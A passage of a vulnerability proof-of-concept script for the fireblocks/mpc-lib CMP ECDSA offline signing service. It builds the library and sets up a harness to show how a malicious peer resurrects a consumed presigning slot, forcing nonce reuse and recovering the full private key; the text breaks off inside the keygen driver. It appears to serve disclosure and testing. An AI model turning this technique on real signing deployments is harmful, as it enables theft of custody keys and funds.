#!/usr/bin/env bash
# ============================================================================================
#  ONE-FILE END-TO-END PoC — fireblocks/mpc-lib, CMP ECDSA offline signing (F-24)
#
#  Non-atomic partial commit in cmp_ecdsa_offline_signing_service::store_presigning_data():
#  each block is published to the live presigning pool INSIDE the batch loop, and the temporary
#  preprocessing data is deleted only AFTER the loop. A rejected later block therefore leaves
#  all earlier blocks published while the temporary (k, chi, GAMMA) survives. Re-submitting the
#  SAME request_id with honest deltas republishes an already CONSUMED slot with the identical
#  R, so the honest party signs two different messages with the same nonce and an attacker
#  recovers the full ECDSA private key.
#
#  Target : https://github.com/fireblocks/mpc-lib  commit 00ae08b7f1bdbb887aedece384aca2f942aae432
#           src/common/cosigner/cmp_ecdsa_offline_signing_service.cpp
#             L273-282  store_preprocessed_data() is called for block i inside the loop
#             L284      delete_preprocessing_data(request_id) only after the whole loop
#           include/cosigner/cmp_ecdsa_offline_signing_service.h L28
#             load_preprocessing_data() is const -> it cannot consume the temporary data
#
#  This file is self-contained: the PoC (C++ source + CMakeLists) is embedded below. Running it
#  does everything:
#    [1/3] fetch the repository at the exact commit (or use --repo DIR) and verify the commit
#          and a clean working tree — the library is NOT modified
#    [2/3] configure + build the unmodified library and the PoC   (needs git, cmake, a C/C++
#          compiler and OpenSSL development files — the repository's own prerequisites)
#    [3/3] run the PoC
#
#  What the PoC runs (keys, messages, nonces, proofs are all generated at runtime by the real
#  library; no hardcoded key/nonce/message/proof):
#    - genuine 2-of-2 CMP keygen (cmp_setup_service rounds 1-5) on secp256k1, secp256r1, stark
#    - genuine preprocessing (start -> offline_mta_response -> offline_mta_verify) for each batch
#    A. attack at signing protocol_version 7 (< MPC_RAND_R_VERSION, supported legacy path):
#       block 1's DELTA is corrupted at store time, block 0 is valid. A.store_presigning_data()
#       throws AFTER block 0 was published; slot 0 is live while the temporary data is alive.
#       A signs msg_1 from slot 0 (valid ECDSA signature, checked with OpenSSL too) -> consumed.
#       The SAME request_id is retried with honest deltas -> accepted; slot 0 is resurrected
#       with the identical k and R. A signs msg_2 -> second valid signature with the SAME r.
#       The ECDSA private key is recovered from the two signatures (unknown s sign handled by
#       trying both and selecting by x*G == pubkey) and equals the sum of both keygen shares.
#    B. the same attack at protocol_version MPC_PROTOCOL_VERSION (13): the library randomises
#       R per message (MPC_RAND_R_VERSION), so the r values differ; the repeated presigning
#       tuple still exposes the key through the per-message hram relation, and the PoC recovers
#       and compares it. This is reported explicitly, not hidden.
#    C. control: the identical flow WITHOUT the mid-batch failure. The store completes, the
#       temporary data is deleted, slot 0 is consumed by signing, the retry is rejected and
#       re-signing the consumed slot is rejected. No nonce reuse, no resurrection.
#
#  usage:  bash poc_f24_presigning_slot_resurrection.sh [options] [-- <poc options>]
#    --repo DIR      use an existing checkout (must be at the pinned commit and clean)
#    --build DIR     build directory to use/create (default: a temporary one)
#    --jobs N        parallel build jobs (default: all cores)
#    --keep          keep the temporary directory (source checkout, logs)
#    --emit-cpp F    write the embedded PoC source to F and exit
#    -h, --help      this text
#    poc options:      --only-secp256k1      run only the secp256k1 scenario
#  exit code:  0 = every check passed   |   1 = a check failed   |   2 = setup error
# ============================================================================================

set -euo pipefail

REPO_URL="https://github.com/fireblocks/mpc-lib.git"
COMMIT="00ae08b7f1bdbb887aedece384aca2f942aae432"

die() { printf '\nSETUP ERROR: %s\n' "$*" >&2; exit 2; }
show_log() { printf '\n----- last lines of %s -----\n' "$1" >&2; tail -n "$2" "$1" >&2; }

REPO="" ; BUILD="" ; EMIT="" ; JOBS="" ; KEEP=0
POC_ARGS=()
while [ $# -gt 0 ]; do
    case "$1" in
        --repo)     [ $# -ge 2 ] || die "--repo needs a directory"     ; REPO="$2"  ; shift 2 ;;
        --build)    [ $# -ge 2 ] || die "--build needs a directory"    ; BUILD="$2" ; shift 2 ;;
        --jobs)     [ $# -ge 2 ] || die "--jobs needs a number"        ; JOBS="$2"  ; shift 2 ;;
        --keep)     KEEP=1 ; shift ;;
        --emit-cpp) [ $# -ge 2 ] || die "--emit-cpp needs a file path" ; EMIT="$2" ; shift 2 ;;
        -h|--help)  awk 'NR > 1 && /^#/ { sub(/^#( |$)/, ""); print; next } NR > 1 { exit }' "$0" ; exit 0 ;;
        --)         shift ; while [ $# -gt 0 ]; do POC_ARGS+=("$1"); shift ; done ;;
        *)          POC_ARGS+=("$1") ; shift ;;
    esac
done
for tool in git cmake; do
    command -v "$tool" >/dev/null 2>&1 || die "$tool is required"
done
case "$REPO"  in /*) ;; ?*) REPO="$PWD/${REPO#./}" ;; esac      # absolute paths only
case "$BUILD" in /*) ;; ?*) BUILD="$PWD/${BUILD#./}" ;; esac

WORK="$(mktemp -d "${TMPDIR:-/tmp}/f24-poc.XXXXXX")"
[ -n "$BUILD" ] || BUILD="$WORK/build"
mkdir -p "$BUILD"
cleanup() {
    if [ "$KEEP" = 1 ]; then printf '\nkept: %s\n' "$WORK"; else rm -rf "$WORK"; fi
}
trap cleanup EXIT

printf '==============================================================================================\n'
printf ' one-file PoC - fireblocks/mpc-lib @ %s - F-24 presigning slot resurrection\n' "$COMMIT"
printf '==============================================================================================\n'

# ======================================================= embedded CMakeLists.txt ==============
mkdir -p "$BUILD/poc-src"
# (the embedded files are written to *.tmp and only moved into place when their content differs,
#  so that reusing a --build directory does not trigger needless recompilation)
cat > "$BUILD/poc-src/CMakeLists.txt.tmp" <<'__F24_EMBEDDED_CMAKE__'
cmake_minimum_required(VERSION 3.13)
project(f24_poc LANGUAGES C CXX)

if(NOT MPC_LIB_SRC)
    message(FATAL_ERROR "pass -DMPC_LIB_SRC=<path of the unmodified mpc-lib checkout>")
endif()

# Same settings as the repository's own top-level CMakeLists.txt, so that src/common is built the
# way the README builds it. The repository itself is added UNMODIFIED as a subdirectory (exactly
# as if it were the top-level project); its test-suite targets are simply not built here.
set(CMAKE_CXX_STANDARD 17)
set(CMAKE_CXX_EXTENSIONS OFF)
if(NOT TARGET OpenSSL::Crypto)
    set(OPENSSL_USE_STATIC_LIBS TRUE)
    add_compile_definitions(OPENSSL_API_COMPAT=0x10101000L)
    find_package(OpenSSL 1.1.1 REQUIRED)
endif()

add_subdirectory("${MPC_LIB_SRC}" mpc-lib)

find_package(Threads REQUIRED)

# the PoC is linked exactly like the repository's own test executables
add_executable(poc_f24 poc_f24.cpp)
target_link_libraries(poc_f24 PRIVATE cosigner Threads::Threads)
__F24_EMBEDDED_CMAKE__

# ======================================================= embedded PoC source =================
cat > "$BUILD/poc-src/poc_f24.cpp.tmp" <<'__F24_EMBEDDED_CPP__'
// ============================================================================================
//  PoC — F-24: non-atomic partial-commit loop in cmp_ecdsa_offline_signing_service::
//        store_presigning_data resurrects consumed presigning slots (ECDSA nonce reuse)
//
//  Target : https://github.com/fireblocks/mpc-lib
//           commit 00ae08b7f1bdbb887aedece384aca2f942aae432      (library is NOT modified)
//  Defect : src/common/cosigner/cmp_ecdsa_offline_signing_service.cpp
//             L273-282  store_presigning_data() publishes block i with
//                       _preprocessing_persistency.store_preprocessed_data(...) INSIDE the loop
//             L284      and only AFTER the loop calls delete_preprocessing_data(request_id)
//           include/cosigner/cmp_ecdsa_offline_signing_service.h L28
//             load_preprocessing_data() is const, so the temporary (k, chi, GAMMA, public_data)
//             cannot be consumed while the batch is being stored.
//           Consequence: if calc_R() rejects a LATER block, every earlier block has already been
//           published to the live presigning pool AND the temporary preprocessing data (from
//           which the same nonce can be re-derived) is still there. Re-submitting the same
//           request_id with honest deltas republishes the consumed slot with the SAME R.
//
//  PARTIES (single honest party; the peer is allowed to deviate)
//    A  honest party  id 11   : stock cmp_ecdsa_offline_signing_service, the repository's own
//                               persistency implementations (copied verbatim from
//                               test/cosigner/setup_test.cpp + test/cosigner/ecdsa_offline_test.cpp)
//    B  malicious peer id 12  : stock library code; it sends a corrupted delta for block 1 of the
//                               first store attempt. It also retains a copy of its OWN presigning
//                               tuple (a malicious peer can always keep its own secret); that is
//                               the attacker-side half of the nonce reuse and is NOT the bug.
//
//  WHAT THE PoC RUNS (all keys/messages/nonces are generated at runtime by the real library)
//    - genuine keygen (cmp_setup_service rounds 1-5, 2-of-2 additive CMP key)
//    - genuine preprocessing (start -> offline_mta_response -> offline_mta_verify)
//    A. attack at protocol_version 7 (< MPC_RAND_R_VERSION, the legacy signing path still
//       supported by ecdsa_sign): block 0 is published, block 1's delta is corrupted ->
//       store_presigning_data throws; slot 0 is live, temporary data for the request is alive.
//       A signs msg1 from slot 0 (real, valid signature) -> slot consumed.
//       Retry of the SAME request with honest deltas succeeds -> slot 0 resurrected, same R.
//       A signs msg2 from slot 0 -> second valid signature with the SAME r.
//       Recover the ECDSA key from the two signatures; it equals the keygen private key
//       (sum of both parties' shares).
//    B. same attack at protocol_version MPC_PROTOCOL_VERSION (13, >= MPC_RAND_R_VERSION):
//       the library randomises R per message, so the r values differ; the same slot reuse
//       still exposes the key (linear relation with the per-message hram). Shown and recovered.
//    C. control: the identical flow WITHOUT the mid-batch failure. store_presigning_data
//       completes, the temporary data is deleted, slot 0 is consumed by signing, and the retry
//       is rejected: no nonce reuse, no resurrection.
//
//  exit code: 0 = every check passed, 1 = a check failed, 2 = harness error
// ============================================================================================

#include <algorithm>
#include <chrono>
#include <cinttypes>
#include <cstdarg>
#include <cstdio>
#include <cstring>
#include <map>
#include <memory>
#include <mutex>
#include <optional>
#include <set>
#include <shared_mutex>
#include <stdexcept>
#include <string>
#include <vector>

#include <openssl/bn.h>
#include <openssl/ec.h>
#include <openssl/ecdsa.h>
#include <openssl/obj_mac.h>
#include <openssl/rand.h>
#include <openssl/sha.h>

#include "cosigner/cmp_setup_service.h"
#include "cosigner/cmp_ecdsa_offline_signing_service.h"
#include "cosigner/cmp_signature_preprocessed_data.h"
#include "cosigner/cmp_key_persistency.h"
#include "cosigner/cosigner_exception.h"
#include "cosigner/mpc_globals.h"
#include "cosigner/bam_ecdsa_cosigner.h"
#include "cosigner/frost_cosigner.h"
#include "cosigner/eddsa_online_signing_service.h"
#include "crypto/elliptic_curve_algebra/elliptic_curve256_algebra.h"
#include "crypto/GFp_curve_algebra/GFp_curve_algebra.h"

using namespace fireblocks::common::cosigner;

static const std::string TENANT_ID("test tenant");
static const uint64_t HONEST_A = 11;
static const uint64_t MALICIOUS_B = 12;

// --------------------------------------------------------------------------------------------
//  [PASS]/[FAIL]/[NOTE] bookkeeping
// --------------------------------------------------------------------------------------------
static int g_checks = 0;
static int g_failures = 0;

static void ck(bool cond, const char* fmt, ...)
{
    char buf[4096];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    ++g_checks;
    if (!cond)
        ++g_failures;
    printf("[%s] %s\n", cond ? "PASS" : "FAIL", buf);
    fflush(stdout);
}

static void note(const char* fmt, ...)
{
    char buf[4096];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("       %s\n", buf);
    fflush(stdout);
}

static std::string hexstr(const uint8_t* p, size_t n)
{
    static const char hexmap[16] = {'0','1','2','3','4','5','6','7','8','9','a','b','c','d','e','f'};
    std::string r;
    r.reserve(n * 2);
    for (size_t i = 0; i < n; ++i)
    {
        r.push_back(hexmap[p[i] >> 4]);
        r.push_back(hexmap[p[i] & 15]);
    }
    return r;
}

template <typename T>
static std::string hexstr(const T* begin, const T* end)
{
    return hexstr(reinterpret_cast<const uint8_t*>(begin), (size_t)(end - begin));
}

template <typename T>
static std::string hexstr(const T& v)
{
    return hexstr(v.data(), v.data() + v.size());
}

static std::string random_id()
{
    uint8_t raw[16];
    if (RAND_bytes(raw, sizeof(raw)) != 1)
        throw std::runtime_error("RAND_bytes failed");
    return hexstr(raw, sizeof(raw));
}

// 32-byte message scalar, generated at runtime; the top byte is cleared so it is < the order of
// every supported curve (secp256k1/r1 are ~2^256, STARK is 252-bit).
static void random_message(elliptic_curve256_scalar_t& msg)
{
    if (RAND_bytes(msg, sizeof(msg)) != 1)
        throw std::runtime_error("RAND_bytes failed");
    msg[0] = 0;
}

static elliptic_curve256_algebra_ctx_t* create_algebra(cosigner_sign_algorithm type)
{
    switch (type)
    {
        case ECDSA_SECP256K1: return elliptic_curve256_new_secp256k1_algebra();
        case ECDSA_SECP256R1: return elliptic_curve256_new_secp256r1_algebra();
        case ECDSA_STARK: return elliptic_curve256_new_stark_algebra();
        default: return NULL;
    }
}

// ============================================================================================
//  Persistency + platform code copied VERBATIM from the repository's own tests.
//  setup_persistency / platform: test/cosigner/setup_test.cpp (declared in test_common.h)
//  preprocessing_persistency / sign_platform: test/cosigner/ecdsa_offline_test.cpp L70-235
// ============================================================================================

class setup_persistency : public cmp_setup_service::setup_key_persistency
{
public:
    std::string dump_key(const std::string& key_id) const;
private:
    bool key_exist(const std::string& key_id) const override;
    void load_key(const std::string& key_id, cosigner_sign_algorithm& algorithm, elliptic_curve256_scalar_t& private_key) const override;
    const std::string get_tenantid_from_keyid(const std::string& key_id) const override;
    void load_key_metadata(const std::string& key_id, cmp_key_metadata& metadata, bool full_load) const override;
    void load_auxiliary_keys(const std::string& key_id, auxiliary_keys& aux) const override;
    void store_key(const std::string& key_id, cosigner_sign_algorithm algorithm, const elliptic_curve256_scalar_t& private_key, uint64_t ttl = 0) override;
    void store_key_metadata(const std::string& key_id, const cmp_key_metadata& metadata, bool allow_override) override;
    void store_auxiliary_keys(const std::string& key_id, const auxiliary_keys& aux) override;
    void store_keyid_tenant_id(const std::string& key_id, const std::string& tenant_id) override;
    void store_setup_data(const std::string& key_id, const setup_data& metadata, bool override) override;
    void load_setup_data(const std::string& key_id, setup_data& metadata) override;
    void store_setup_commitments(const std::string& key_id, const std::map<uint64_t, commitment>& commitments) override;
    void load_setup_commitments(const std::string& key_id, std::map<uint64_t, commitment>& commitments) override;
    void delete_temporary_key_data(const std::string& key_id, bool delete_key = false) override;

    struct key_info
    {
        cosigner_sign_algorithm algorithm;
        elliptic_curve256_scalar_t private_key;
        std::optional<cmp_key_metadata> metadata;
        auxiliary_keys aux_keys;
    };

    mutable std::shared_mutex _mutex;
    std::map<std::string, key_info> _keys;
    std::map<std::string, setup_data> _setup_data;
    std::map<std::string, std::map<uint64_t, commitment>> _commitments;
};

std::string setup_persistency::dump_key(const std::string& key_id) const
{
    auto it = _keys.find(key_id);
    if (it == _keys.end())
        throw cosigner_exception(cosigner_exception::BAD_KEY);
    return hexstr(it->second.private_key, &it->second.private_key[sizeof(elliptic_curve256_scalar_t)]);
}

bool setup_persistency::key_exist(const std::string& key_id) const
{
    std::shared_lock lock(_mutex);
    return _keys.find(key_id) != _keys.end();
}

void setup_persistency::load_key(const std::string& key_id, cosigner_sign_algorithm& algorithm, elliptic_curve256_scalar_t& private_key) const
{
    std::shared_lock lock(_mutex);
    auto it = _keys.find(key_id);
    if (it == _keys.end())
        throw cosigner_exception(cosigner_exception::BAD_KEY);
    memcpy(private_key, it->second.private_key, sizeof(elliptic_curve256_scalar_t));
    algorithm = it->second.algorithm;
}

const std::string setup_persistency::get_tenantid_from_keyid(const std::string& key_id) const
{
    return TENANT_ID;
}

void setup_persistency::load_key_metadata(const std::string& key_id, cmp_key_metadata& metadata, bool full_load) const
{
    std::shared_lock lock(_mutex);
    auto it = _keys.find(key_id);
    if (it == _keys.end())
        throw cosigner_exception(cosigner_exception::BAD_KEY);
    metadata = it->second.metadata.value();
}

void setup_persistency::load_auxiliary_keys(const std::string& key_id, auxiliary_keys& aux) const
{
    std::shared_lock lock(_mutex);
    auto it = _keys.find(key_id);
    if (it == _keys.end())
        throw cosigner_exception(cosigner_exception::BAD_KEY);
    aux = it->second.aux_keys;
}

void setup_persistency::store_key(const std::string& key_id, cosigner_sign_algorithm algorithm, const elliptic_curve256_scalar_t& private_key, uint64_t ttl)
{
    std::unique_lock lock(_mutex);
    auto& info = _keys[key_id];
    memcpy(info.private_key, private_key, sizeof(elliptic_curve256_scalar_t));
    info.algorithm = algorithm;
}

void setup_persistency::store_key_metadata(const std::string& key_id, const cmp_key_metadata& metadata, bool allow_override)
{
    std::unique_lock lock(_mutex);
    auto& info = _keys[key_id];
    if (!allow_override && info.metadata)
        throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);

    info.metadata = metadata;
}

void setup_persistency::store_auxiliary_keys(const std::string& key_id, const auxiliary_keys& aux)
{
    std::unique_lock lock(_mutex);
    auto& info = _keys[key_id];
    info.aux_keys = aux;
}

void setup_persistency::store_keyid_tenant_id(const std::string& key_id, const std::string& tenant_id) {}

void setup_persistency::store_setup_data(const std::string& key_id, const setup_data& metadata, bool override)
{
    std::unique_lock lock(_mutex);
    _setup_data[key_id] = metadata;
}

void setup_persistency::load_setup_data(const std::string& key_id, setup_data& metadata)
{
    std::shared_lock lock(_mutex);
    if (_setup_data.find(key_id) == _setup_data.end())
        throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
    metadata = _setup_data[key_id];
}

void setup_persistency::store_setup_commitments(const std::string& key_id, const std::map<uint64_t, commitment>& commitments)
{
    std::unique_lock lock(_mutex);
    if (_commitments.find(key_id) != _commitments.end())
        throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);

    _commitments[key_id] = commitments;
}

void setup_persistency::load_setup_commitments(const std::string& key_id, std::map<uint64_t, commitment>& commitments)
{
    std::shared_lock lock(_mutex);
    commitments = _commitments[key_id];
}

void setup_persistency::delete_temporary_key_data(const std::string& key_id, bool delete_key)
{
    std::unique_lock lock(_mutex);
    _setup_data.erase(key_id);
    _commitments.erase(key_id);
    if (delete_key)
        _keys.erase(key_id);
}

class platform : public platform_service
{
public:
    platform(uint64_t id) : _id(id) {}
private:
    void gen_random(size_t len, uint8_t* random_data) const override
    {
        RAND_bytes(random_data, len);
    }

    uint64_t now_msec() const override { return std::chrono::time_point_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now()).time_since_epoch().count(); }

    const std::string get_current_tenantid() const override {return TENANT_ID;}
    uint64_t get_id_from_keyid(const std::string& key_id) const override {return _id;}
    void derive_initial_share(const share_derivation_args& derive_from, cosigner_sign_algorithm algorithm, elliptic_curve256_scalar_t* key) const override {assert(0);}
    byte_vector_t encrypt_for_player(const uint64_t id, const byte_vector_t& data, const std::optional<std::string>& verify_modulus = std::nullopt) const override {return data;}
    byte_vector_t decrypt_message(const byte_vector_t& encrypted_data) const override  {return encrypted_data;}
    bool backup_key(const std::string& key_id, cosigner_sign_algorithm algorithm, const elliptic_curve256_scalar_t& private_key, const cmp_key_metadata& metadata, const auxiliary_keys& aux) override {return true;}
    void on_start_signing(const std::string& key_id, const std::string& txid, const signing_data& data, const std::string& metadata_json, const std::set<std::string>& players, const signing_type signature_type) override {}
    void fill_signing_info_from_metadata(const std::string& metadata, std::vector<uint32_t>& flags) const override {assert(0);}
    void fill_eddsa_signing_info_from_metadata(std::vector<eddsa_signature_data>& info, const std::string& metadata) const override {assert(0);}
    void fill_bam_signing_info_from_metadata(std::vector<bam_signing_properties>& info, const std::string& metadata) const override {assert(0);}
    void fill_frost_signing_info_from_metadata(std::vector<frost_signing_properties>& info, const std::string& metadata) const override {assert(0);}
    bool is_client_id(uint64_t player_id) const override {return false;}
    void mark_key_setup_in_progress(const std::string& key_id) const override {}
    void clear_key_setup_in_progress(const std::string& key_id) const override {}
    void prepare_for_signing(const std::string& key_id, const std::string tx_id) override {}
    uint64_t _id;
};

struct setup_info
{
    setup_info(uint64_t id, setup_persistency& persistency) : platform_service(id), setup_service(platform_service, persistency) {}
    platform platform_service;
    cmp_setup_service setup_service;
};

class sign_platform : public platform_service
{
public:
    sign_platform(uint64_t id) : _id(id), _positive_r(false) {}
    void set_positive_r(bool positive_r) {_positive_r = positive_r;}
private:
    void gen_random(size_t len, uint8_t* random_data) const override
    {
        RAND_bytes(random_data, len);
    }

    uint64_t now_msec() const override { return std::chrono::time_point_cast<std::chrono::milliseconds>(std::chrono::steady_clock::now()).time_since_epoch().count(); }

    const std::string get_current_tenantid() const override {return TENANT_ID;}
    uint64_t get_id_from_keyid(const std::string& key_id) const override {return _id;}
    void derive_initial_share(const share_derivation_args& derive_from, cosigner_sign_algorithm algorithm, elliptic_curve256_scalar_t* key) const override {assert(0);}
    byte_vector_t encrypt_for_player(const uint64_t id, const byte_vector_t& data, const std::optional<std::string>& verify_modulus = std::nullopt) const override {return data;}
    byte_vector_t decrypt_message(const byte_vector_t& encrypted_data) const override {return encrypted_data;}
    bool backup_key(const std::string& key_id, cosigner_sign_algorithm algorithm, const elliptic_curve256_scalar_t& private_key, const cmp_key_metadata& metadata, const auxiliary_keys& aux) override {return true;}
    void on_start_signing(const std::string& key_id, const std::string& txid, const signing_data& data, const std::string& metadata_json, const std::set<std::string>& players, const signing_type signature_type) override {}
    void fill_signing_info_from_metadata(const std::string& metadata, std::vector<uint32_t>& flags) const override
    {
        for (auto i = flags.begin(); i != flags.end(); ++i)
            *i = _positive_r ? POSITIVE_R : 0;
    }
    virtual void fill_eddsa_signing_info_from_metadata(std::vector<eddsa_signature_data>& info, const std::string& metadata) const override
    {

    }

    virtual void fill_bam_signing_info_from_metadata(std::vector<bam_signing_properties>& info, const std::string& metadata) const override
    {
        if (metadata != "")
        {
            info[0].flags = POSITIVE_R;
        }
    }
    virtual void fill_frost_signing_info_from_metadata(std::vector<frost_signing_properties>& info, const std::string& metadata) const override
    {

    }
    bool is_client_id(uint64_t player_id) const override {return false;}
    void mark_key_setup_in_progress(const std::string& key_id) const override {}
    void clear_key_setup_in_progress(const std::string& key_id) const override {}
    void prepare_for_signing(const std::string& key_id, const std::string tx_id) override {}

    const uint64_t _id;
    bool _positive_r;
};

static uint8_t ZERO[sizeof(cmp_signature_preprocessed_data)] = {0};

class preprocessing_persistency : public cmp_ecdsa_offline_signing_service::preprocessing_persistency
{
    void store_preprocessing_metadata(const std::string& request_id, const preprocessing_metadata& data, bool override) override
    {
        std::unique_lock lock(_mutex);
        if (!override && _metadata.find(request_id) != _metadata.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        _metadata[request_id] = data;
    }

    void load_preprocessing_metadata(const std::string& request_id, preprocessing_metadata& data) const override
    {
        std::shared_lock lock(_mutex);
        auto it = _metadata.find(request_id);
        if (it == _metadata.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        data = it->second;
    }

    void store_preprocessing_data(const std::string& request_id, uint64_t index, const ecdsa_preprocessing_data& data) override
    {
        std::unique_lock lock(_mutex);
        _signing_data[request_id][index] = data;
    }

    void load_preprocessing_data(const std::string& request_id, uint64_t index, ecdsa_preprocessing_data& data) const override
    {
        std::shared_lock lock(_mutex);
        auto it = _signing_data.find(request_id);
        if (it == _signing_data.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        auto index_it = it->second.find(index);
        if (index_it == it->second.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        data = index_it->second;
    }

    void delete_preprocessing_data(const std::string& request_id) override
    {
        std::unique_lock lock(_mutex);
        _metadata.erase(request_id);
        _signing_data.erase(request_id);
    }

    void create_preprocessed_data(const std::string& key_id, uint64_t size) override
    {
        std::unique_lock lock(_mutex);
        auto it = _preprocessed_data.find(key_id);
        if (it != _preprocessed_data.end())
        {
            if (it->second.size() != size)
                throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        }
        else
            _preprocessed_data.emplace(key_id, std::move(std::vector<cmp_signature_preprocessed_data>(size)));
    }

    void store_preprocessed_data(const std::string& key_id, uint64_t index, const cmp_signature_preprocessed_data& data) override
    {
        std::unique_lock lock(_mutex);
        auto it = _preprocessed_data.find(key_id);
        if (it == _preprocessed_data.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size())
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        // Stricter than the repo's test mock, which overwrites silently: a live slot must not be
        // writable again. The attack does not need an overwrite (the target slot is empty at retry
        // time), so this only removes an objection.
        if (memcmp(it->second[index].k.data, ZERO, sizeof(cmp_signature_preprocessed_data)) != 0)
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        it->second[index] = data;
    }

    void load_preprocessed_data(const std::string& key_id, uint64_t index, cmp_signature_preprocessed_data& data) override
    {
        std::unique_lock lock(_mutex);
        auto it = _preprocessed_data.find(key_id);
        if (it == _preprocessed_data.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size() || memcmp(it->second[index].k.data, ZERO, sizeof(cmp_signature_preprocessed_data)) == 0)
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        data = it->second[index];
        memset(it->second[index].k.data, 0, sizeof(cmp_signature_preprocessed_data));
    }

    void delete_preprocessed_data(const std::string& key_id) override
    {
        std::unique_lock lock(_mutex);
        _preprocessed_data.erase(key_id);
    }

public:
    // ------------------------------------------------------------------------------------
    //  HARNESS-ONLY, READ-ONLY inspection. These methods do not modify the store and are
    //  used to observe the state the library left behind (they are not called by the library).
    // ------------------------------------------------------------------------------------
    // harness-only: attempt a write through the library-facing method and report whether the
    // store refused it. Used to show that a LIVE slot cannot be written again.
    bool try_store_presigning_slot(const std::string& key_id, uint64_t index, const cmp_signature_preprocessed_data& data)
    {
        try { store_preprocessed_data(key_id, index, data); return true; }
        catch (const cosigner_exception&) { return false; }
    }

    bool has_temporary_metadata(const std::string& request_id) const
    {
        std::shared_lock lock(_mutex);
        return _metadata.find(request_id) != _metadata.end();
    }

    bool has_temporary_data(const std::string& request_id, uint64_t index) const
    {
        std::shared_lock lock(_mutex);
        auto it = _signing_data.find(request_id);
        return it != _signing_data.end() && it->second.find(index) != it->second.end();
    }

    bool has_presigning_slot(const std::string& key_id, uint64_t index) const
    {
        std::shared_lock lock(_mutex);
        auto it = _preprocessed_data.find(key_id);
        if (it == _preprocessed_data.end() || index >= it->second.size())
            return false;
        return memcmp(it->second[index].k.data, ZERO, sizeof(cmp_signature_preprocessed_data)) != 0;
    }

    cmp_signature_preprocessed_data peek_presigning_slot(const std::string& key_id, uint64_t index) const
    {
        std::shared_lock lock(_mutex);
        auto it = _preprocessed_data.find(key_id);
        if (it == _preprocessed_data.end() || index >= it->second.size())
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        if (memcmp(it->second[index].k.data, ZERO, sizeof(cmp_signature_preprocessed_data)) == 0)
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        return it->second[index];
    }

    // ATTACKER-SIDE deviation, used only for the malicious peer B: a malicious party can always
    // keep a copy of its own presigning tuple (its own secrets) and reuse it. This is not part of
    // the library vulnerability; it only supplies the peer's half of the nonce reuse.
    void restore_presigning_slot_for_attacker(const std::string& key_id, uint64_t index, const cmp_signature_preprocessed_data& data)
    {
        std::unique_lock lock(_mutex);
        auto it = _preprocessed_data.find(key_id);
        if (it == _preprocessed_data.end() || index >= it->second.size())
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        it->second[index] = data;
    }

private:
    mutable std::shared_mutex _mutex;
    std::map<std::string, preprocessing_metadata> _metadata;
    std::map<std::string, std::map<uint64_t, ecdsa_preprocessing_data>> _signing_data;
    std::map<std::string, std::vector<cmp_signature_preprocessed_data>> _preprocessed_data;
};

struct offline_siging_info
{
    offline_siging_info(uint64_t id, const cmp_key_persistency& key_persistency) : platform_service(id), signing_service(platform_service, key_persistency, persistency) {}
    sign_platform platform_service;
    preprocessing_persistency persistency;
    cmp_ecdsa_offline_signing_service signing_service;
};

// ============================================================================================
//  Plain (no catch2) re-implementation of the repository's create_secret() keygen driver:
//  the exact same five API rounds with the same arguments as test/cosigner/setup_test.cpp.
// ============================================================================================
static void generate_key(std::map<uint64_t, setup_persistency>& players, cosigner_sign_algorithm type,
                         const std::string& key_id, elliptic_curve256_point_t& pubkey)
{
    std::unique_ptr<elliptic_curve256_algebra_ctx_t, void(*)(elliptic_curve256_algebra_ctx_t*)> algebra(create_algebra(type), elliptic_curve256_algebra_ctx_free);
    if (!algebra)
        throw std::runtime_error("unsupported algorithm");
    const size_t pubkey_size = algebra->point_size(algebra.get());
    memset(pubkey, 0, sizeof(elliptic_curve256_point_t));

    std::vector<uint64_t> players_ids;
    std::map<uint64_t, std::unique_ptr<setup_info>> services;
    for (auto i = players.begin(); i != players.end(); ++i)
    {
        services.emplace(i->first, std::make_unique<setup_info>(i->first, i->second));
        players_ids.push_back(i->first);
    }

    std::map<uint64_t, commitment> commitments;
    for (auto i = services.begin(); i != services.end(); ++i)
    {
        commitment commit;
        i->second->setup_service.generate_setup_commitments(key_id, TENANT_ID, type, players_ids, (uint8_t)players_ids.size(), 0, {}, commit);
        commitments[i->first] = commit;
    }

    std::map<uint64_t, setup_decommitment> decommitments;
    for (auto i = services.begin(); i != services.end(); ++i)
    {
        setup_decommitment decommitment;
        i->second->setup_service.store_setup_commitments(key_id, commitments, MPC_PROTOCOL_VERSION, decommitment);
        decommitments[i->first] = decommitment;
    }

    std::map<uint64_t, setup_zk_proofs> proofs;
    for (auto i = services.begin(); i != services.end(); ++i)
    {
        setup_zk_proofs proof;
        i->second->setup_service.generate_setup_proofs(key_id, decommitments, proof);
        proofs[i->first] = proof;
    }

    std::map<uint64_t, std::map<uint64_t, byte_vector_t>> paillier_large_factor_proofs;
    for (auto i = services.begin(); i != services.end(); ++i)
        i->second->setup_service.verify_setup_proofs(key_id, proofs, paillier_large_factor_proofs[i->first]);

    bool first = true;
    for (auto i = services.begin(); i != services.end(); ++i)
    {
        std::string public_key;
        cosigner_sign_algorithm algorithm;
        i->second->setup_service.create_secret(key_id, paillier_large_factor_proofs, public_key, algorithm);
        if (algorithm != type || public_key.size() != pubkey_size)
